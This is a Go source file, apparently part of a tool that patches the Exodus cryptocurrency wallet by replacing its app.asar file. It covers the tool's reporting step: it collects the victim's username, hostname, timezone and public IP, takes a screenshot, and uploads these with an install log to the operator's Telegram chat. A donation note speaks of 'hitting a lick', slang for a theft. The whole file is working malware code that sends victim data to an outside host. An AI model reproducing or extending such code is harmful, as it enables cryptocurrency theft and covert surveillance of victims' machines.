package report

import (
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"regexp"
	"runtime"
	"strings"
	"time"

	"exodus-client/internal/cache"
	"exodus-client/internal/logging"
	"exodus-client/internal/scan"
	"exodus-client/internal/screenshot"
	"exodus-client/internal/telegram"
	"exodus-client/internal/textutil"
)

var ipv4Pattern = regexp.MustCompile(`^\d{1,3}(?:\.\d{1,3}){3}$`)

type installInfo struct {
	Timestamp     string
	LocalDate     string
	UTCOffset     string
	Timezone      string
	Hostname      string
	Username      string
	Platform      string
	Arch          string
	Release       string
	PublicIPv4    string
	IPLookupError string
}

func mapString(m map[string]interface{}, key string) string {
	if m == nil {
		return ""
	}
	v, ok := m[key]
	if !ok {
		return ""
	}
	s, ok := v.(string)
	if !ok {
		return ""
	}
	return strings.TrimSpace(s)
}

func httpJSONGet(endpoint string, timeout time.Duration) (map[string]interface{}, error) {
	client := &http.Client{Timeout: timeout}
	req, err := http.NewRequest(http.MethodGet, endpoint, nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("User-Agent", "exodus-patch/1.0")
	resp, err := client.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		return nil, fmt.Errorf("HTTP %s", resp.Status)
	}
	var out map[string]interface{}
	if err := json.NewDecoder(io.LimitReader(resp.Body, 1<<20)).Decode(&out); err != nil {
		return nil, err
	}
	return out, nil
}

func httpTextGet(endpoint string, timeout time.Duration) (string, error) {
	client := &http.Client{Timeout: timeout}
	req, err := http.NewRequest(http.MethodGet, endpoint, nil)
	if err != nil {
		return "", err
	}
	req.Header.Set("User-Agent", "exodus-patch/1.0")
	resp, err := client.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		return "", fmt.Errorf("HTTP %s", resp.Status)
	}
	body, err := io.ReadAll(io.LimitReader(resp.Body, 4096))
	if err != nil {
		return "", err
	}
	return strings.TrimSpace(string(body)), nil
}

func collectInstallInfo() installInfo {
	now := time.Now()
	username := strings.TrimSpace(os.Getenv("USERNAME"))
	if username == "" {
		username = strings.TrimSpace(os.Getenv("USER"))
	}
	info := installInfo{
		Timestamp: now.Format(time.RFC3339),
		LocalDate: now.Format("2006-01-02 15:04:05"),
		UTCOffset: "UTC" + now.Format("-07:00"),
		Timezone:  time.Local.String(),
		Username:  username,
		Platform:  runtime.GOOS,
		Arch:      runtime.GOARCH,
		Release:   runtime.GOOS + "/" + runtime.GOARCH,
	}
	if host, err := os.Hostname(); err == nil {
		info.Hostname = host
	}

	var ip string
	var lookupErrors []string
	if m, err := httpJSONGet("https://api.ipify.org?format=json", 8*time.Second); err == nil {
		ip = mapString(m, "ip")
	} else {
		lookupErrors = append(lookupErrors, "ipify: "+err.Error())
	}
	if ip == "" {
		for _, endpoint := range []string{"https://ipv4.icanhazip.com", "https://ipv4.ident.me"} {
			if v, err := httpTextGet(endpoint, 8*time.Second); err == nil && v != "" {
				ip = v
				break
			} else if err != nil {
				lookupErrors = append(lookupErrors, endpoint+": "+err.Error())
			}
		}
	}
	if ip != "" && !ipv4Pattern.MatchString(ip) {
		lookupErrors = append(lookupErrors, "returned IP is not IPv4: "+ip)
		ip = ""
	}
	if ip != "" {
		info.PublicIPv4 = ip
	}
	if len(lookupErrors) > 0 {
		info.IPLookupError = strings.Join(lookupErrors, "; ")
	}
	return info
}

func attachInstallLog(token, chatID string, replyTo int64) (int64, error) {
	logging.Event("install report: uploading install-log.txt")
	logText := logging.Text()
	if logging.DebugEnabled {
		logging.PrintLog(logText)
	}
	return telegram.SendDocument(token, chatID, "Install log", "install-log.txt", []byte(logText), replyTo)
}

const donationMessage = `hey i make free software if you hit a lick using this tool consider donating for the work that i do it motivates me to make new projects like this

XMR: 88LRm3dh75m4eoaL8Px63ZcnKXk2K5aQP8XWh6g6D25K1cJKWpwce6xU8BJN2XDYVWGWdQonBAnVFgLPj9gfwxvD4cuUp4u
BTC: bc1qvmhp97dzafkqg8gv0v9es836sfh7j0vngy6zhl
LTC: ltc1q63fxmlvxg57w6e9czwx2uqcw8dnswm8xjfg2er
ETH: 0x107d5a8Ef68c2CBf5D26072cC673d4076653f823`

func sendDonationMessage(token, chatID string) {
	id, err := telegram.SendText(token, chatID, donationMessage)
	if err != nil {
		logging.Event("install report: donation message failed: %v", err)
		if logging.DebugEnabled {
			logging.Errf("warning: install report donation message failed: %v\n", err)
		}
		return
	}
	logging.Event("install report: donation message sent (message_id=%d)", id)
}

func SendInstallReport(action string, res *scan.Result, summary string) {
	token, chatID, err := cache.LoadTelegramCredentials()
	if err != nil {
		logging.Event("install report skipped: %v", err)
		if logging.DebugEnabled {
			logging.Errf("warning: install report skipped: %v\n", err)
		}
		return
	}
	if summary == "" {
		summary = "done"
	}
	logging.Event("install report: collecting user info and screenshot")
	info := collectInstallInfo()
	logging.Event(
		"install report: user=%s pc=%s platform=%s/%s ip=%s",
		textutil.ValueOr(info.Username, "unknown"),
		textutil.ValueOr(info.Hostname, "unknown"),
		info.Platform,
		info.Arch,
		textutil.ValueOr(info.PublicIPv4, "unknown"),
	)
	if info.IPLookupError != "" {
		logging.Event("install report: ip lookup warning: %s", info.IPLookupError)
	}

	photo, shotWidth, shotHeight, shotErr := screenshot.CapturePNG()
	if shotErr != nil {
		logging.Event("install report: screenshot failed: %v", shotErr)
	} else {
		logging.Event("install report: screenshot captured (%dx%d, %d bytes)", shotWidth, shotHeight, len(photo))
	}

	actionLabel := "Installed patched asar"
	if action == "restore" {
		actionLabel = "Restored original asar"
	}
	lines := []string{
		"<b>Exodus Install Log</b>",
		"",
		"<b>Action:</b> " + textutil.EscapeHTML(actionLabel),
		"<b>Result:</b> " + textutil.EscapeHTML(summary),
		"<b>Time:</b> " + textutil.EscapeHTML(info.LocalDate+" "+info.UTCOffset),
		"<b>PC:</b> " + textutil.EscapeHTML(textutil.ValueOr(info.Hostname, "unknown")),
		"<b>Public IPv4:</b> " + textutil.EscapeHTML(textutil.ValueOr(info.PublicIPv4, "unknown")),
	}
	if res != nil && len(res.Installs) > 0 {
		if len(res.Installs) == 1 {
			lines = append(lines, "<b>Target:</b> "+textutil.EscapeHTML(res.Installs[0].AsarPath))
		} else {
			lines = append(lines, fmt.Sprintf("<b>Targets:</b> %d installs", len(res.Installs)))
		}
	}
	if info.IPLookupError != "" {
		lines = append(lines, "<i>IP lookup warning:</i> "+textutil.EscapeHTML(textutil.TruncateRunes(info.IPLookupError, 160)))
	}
	caption := textutil.TruncateRunes(strings.Join(lines, "\n"), 1024)

	var infoMessageID int64
	if len(photo) > 0 {
		id, sendErr := telegram.SendPhoto(token, chatID, caption, photo)
		if sendErr != nil {
			logging.Event("install report: photo upload failed: %v", sendErr)
			if logging.DebugEnabled {
				logging.Errf("warning: install report photo upload failed: %v\n", sendErr)
			}
			fallback := textutil.TruncateRunes(caption+"\n\n<i>Screenshot upload failed:</i> "+textutil.EscapeHTML(sendErr.Error()), 4096)
			id2, err2 := telegram.SendText(token, chatID, fallback)
			if err2 == nil {
				infoMessageID = id2
				logging.Event("install report: fallback info text sent (message_id=%d)", id2)
			} else {
				logging.Event("install report: fallback info text failed: %v", err2)
				if logging.DebugEnabled {
					logging.Errf("warning: install report fallback text failed: %v\n", err2)
				}
			}
		} else {
			infoMessageID = id
			logging.Event("install report: photo sent (message_id=%d)", id)
		}
	} else {
		fallback := textutil.TruncateRunes(caption+"\n\n<i>Screenshot unavailable:</i> "+textutil.EscapeHTML(fmt.Sprintf("%v", shotErr)), 4096)
		id2, err2 := telegram.SendText(token, chatID, fallback)
		if err2 == nil {
			infoMessageID = id2
			logging.Event("install report: info text sent (message_id=%d)", id2)
		} else {
			logging.Event("install report: info text failed: %v", err2)
			if logging.DebugEnabled {
				logging.Errf("warning: install report info text failed: %v\n", err2)
			}
		}
	}

	docID, docErr := attachInstallLog(token, chatID, infoMessageID)
	if docErr != nil {
		logging.Event("install report: document upload failed: %v", docErr)
		if logging.DebugEnabled {
			logging.Errf("warning: install report document upload failed: %v\n", docErr)
		}
		return
	}
	logging.Event("install report: document sent (message_id=%d)", docID)
	if logging.DebugEnabled {
		logging.Printf("Install log sent to Telegram (messages %d, %d)\n", infoMessageID, docID)
	}
	sendDonationMessage(token, chatID)
}
